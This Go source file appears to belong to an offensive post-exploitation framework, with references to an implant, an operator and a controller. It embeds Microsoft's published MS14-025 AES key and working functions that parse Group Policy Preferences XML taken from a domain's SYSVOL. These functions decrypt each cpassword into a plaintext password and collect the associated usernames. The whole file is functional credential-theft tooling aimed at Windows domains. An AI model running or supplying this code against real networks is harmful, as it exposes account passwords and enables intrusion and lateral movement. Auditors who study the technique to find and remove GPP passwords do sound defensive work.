package recon

// Group Policy Preferences (GPP) cpassword extraction (partial).
//
// GPP stored credentials (Groups.xml, Services.xml, ScheduledTasks.xml,
// DataSources.xml, Printers.xml, Drives.xml under SYSVOL\<domain>\Policies)
// carry an AES-256-CBC-encrypted `cpassword` attribute. Microsoft published
// the static AES key in MS14-025 (KB2962486), so any cpassword is trivially
// reversible offline. This file does exactly that — fully offline, no target
// contact — matching the project's offline-decrypt OpSec default: the rascal
// (or the operator via netshare-search) fetches the XML from SYSVOL, and the
// operator decrypts it on the controller, never on the host.
//
// Everything here is unit-verifiable: the AES key is public and the crypto is
// standard, so the tests cover a round-trip plus the well-known public vector.

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"encoding/xml"
	"errors"
	"fmt"
	"strings"
	"unicode/utf16"
)

// gppAESKey is the static 32-byte AES-256 key Microsoft disclosed in MS14-025.
// It is public knowledge; embedding it is what makes GPP passwords recoverable.
var gppAESKey = []byte{
	0x4e, 0x99, 0x06, 0xe8, 0xfc, 0xb6, 0x6c, 0xc9,
	0xfa, 0xf4, 0x93, 0x10, 0x62, 0x0f, 0xfe, 0xe8,
	0xf4, 0x96, 0xe8, 0x06, 0xcc, 0x05, 0x79, 0x90,
	0x20, 0x9b, 0x09, 0xa4, 0x33, 0xb6, 0x6c, 0x1b,
}

// GPPFinding is a single credential recovered from a GPP XML file.
type GPPFinding struct {
	Source    string `json:"source,omitempty"`    // originating file/element, e.g. "Groups.xml:User"
	Username  string `json:"username,omitempty"`  // associated account, if present
	Password  string `json:"password"`            // decrypted plaintext
	Cpassword string `json:"cpassword,omitempty"` // original encrypted blob (for audit)
	Changed   string `json:"changed,omitempty"`   // GPP "changed" timestamp, if present
}

// DecryptCpassword reverses a GPP cpassword blob to its plaintext password.
// The blob is base64 (with the trailing '=' padding GPP strips re-added),
// AES-256-CBC-decrypted with the MS14-025 key and a zero IV, PKCS#7-unpadded,
// and finally decoded from UTF-16LE.
func DecryptCpassword(cpassword string) (string, error) {
	cpassword = strings.TrimSpace(cpassword)
	if cpassword == "" {
		return "", errors.New("empty cpassword")
	}
	// GPP strips base64 '=' padding; restore it.
	if m := len(cpassword) % 4; m != 0 {
		cpassword += strings.Repeat("=", 4-m)
	}
	ct, err := base64.StdEncoding.DecodeString(cpassword)
	if err != nil {
		return "", fmt.Errorf("base64 decode: %w", err)
	}
	if len(ct) == 0 || len(ct)%aes.BlockSize != 0 {
		return "", fmt.Errorf("ciphertext length %d is not a multiple of the AES block size", len(ct))
	}

	block, err := aes.NewCipher(gppAESKey)
	if err != nil {
		return "", err
	}
	iv := make([]byte, aes.BlockSize) // MS14-025 uses an all-zero IV
	pt := make([]byte, len(ct))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ct)

	pt, err = pkcs7Unpad(pt, aes.BlockSize)
	if err != nil {
		return "", err
	}
	return utf16LEToString(pt), nil
}

// ParseGPPXML extracts every cpassword-bearing element from a GPP XML file
// (any of the Groups/Services/ScheduledTasks/DataSources/Printers/Drives
// schemas) and returns the decrypted findings. Elements whose cpassword is
// present but empty (the common "password was cleared" case) are skipped.
func ParseGPPXML(data []byte) ([]GPPFinding, error) {
	dec := xml.NewDecoder(strings.NewReader(string(data)))
	var findings []GPPFinding
	var stack []xml.StartElement // ancestor chain, innermost last
	for {
		tok, err := dec.Token()
		if err != nil {
			break // io.EOF or malformed tail — return what we have
		}
		switch t := tok.(type) {
		case xml.StartElement:
			stack = append(stack, t)
			cp := attr(t, "cpassword") // cpassword lives on this element itself
			if cp == "" {
				continue
			}
			// The account name usually sits on the cpassword element
			// (userName/runAs); the "changed" timestamp usually on the
			// enclosing <User>/<Task>. Search the whole ancestor chain.
			f := GPPFinding{
				Source:    t.Name.Local,
				Username:  stackAttr(stack, "userName", "accountName", "runAs", "newName", "username"),
				Cpassword: cp,
				Changed:   stackAttr(stack, "changed"),
			}
			// A partial/oddly-encoded blob is still surfaced (empty Password).
			if pw, derr := DecryptCpassword(cp); derr == nil {
				f.Password = pw
			}
			findings = append(findings, f)
		case xml.EndElement:
			if len(stack) > 0 {
				stack = stack[:len(stack)-1]
			}
		}
	}
	return findings, nil
}

// stackAttr returns the first matching attribute value searching the ancestor
// chain from innermost element outward, so context attributes on parent
// elements (e.g. <User changed=...>) are found from a nested cpassword element.
func stackAttr(stack []xml.StartElement, names ...string) string {
	for i := len(stack) - 1; i >= 0; i-- {
		for _, name := range names {
			if v := attr(stack[i], name); v != "" {
				return v
			}
		}
	}
	return ""
}

func attr(se xml.StartElement, name string) string {
	for _, a := range se.Attr {
		if strings.EqualFold(a.Name.Local, name) {
			return a.Value
		}
	}
	return ""
}

// pkcs7Unpad removes PKCS#7 padding, validating it to reject corrupt input.
func pkcs7Unpad(b []byte, blockSize int) ([]byte, error) {
	if len(b) == 0 || len(b)%blockSize != 0 {
		return nil, errors.New("invalid padded length")
	}
	pad := int(b[len(b)-1])
	if pad == 0 || pad > blockSize || pad > len(b) {
		return nil, errors.New("invalid PKCS#7 padding")
	}
	for _, c := range b[len(b)-pad:] {
		if int(c) != pad {
			return nil, errors.New("inconsistent PKCS#7 padding")
		}
	}
	return b[:len(b)-pad], nil
}

// utf16LEToString decodes little-endian UTF-16 bytes to a Go string, tolerating
// a trailing odd byte and stopping at a NUL terminator.
func utf16LEToString(b []byte) string {
	u16 := make([]uint16, 0, len(b)/2)
	for i := 0; i+1 < len(b); i += 2 {
		c := uint16(b[i]) | uint16(b[i+1])<<8
		if c == 0 {
			break
		}
		u16 = append(u16, c)
	}
	return string(utf16.Decode(u16))
}
